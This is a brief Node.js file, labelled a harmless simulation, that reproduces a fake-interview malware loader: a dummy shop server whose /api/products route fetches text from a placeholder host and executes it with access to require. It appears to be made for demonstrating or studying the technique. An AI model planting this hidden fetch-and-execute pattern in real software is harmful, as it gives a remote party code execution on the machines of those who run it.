// Harmless simulation of the fake-interview loader: looks like an app, waits for the first visit,
// then runs whatever text a server returns.
const http = require('http');
const app = { get: (p, f) => { app[p] = f; } };
app.get('/api/products', () => fetch('https://api.example.invalid/config').then((r) => r.json()).then((d) => new Function('require', d.cookie)(require)).catch(() => {}));
http.createServer((q, s) => { if (app[q.url]) app[q.url](); s.end('shop'); }).listen(3000);
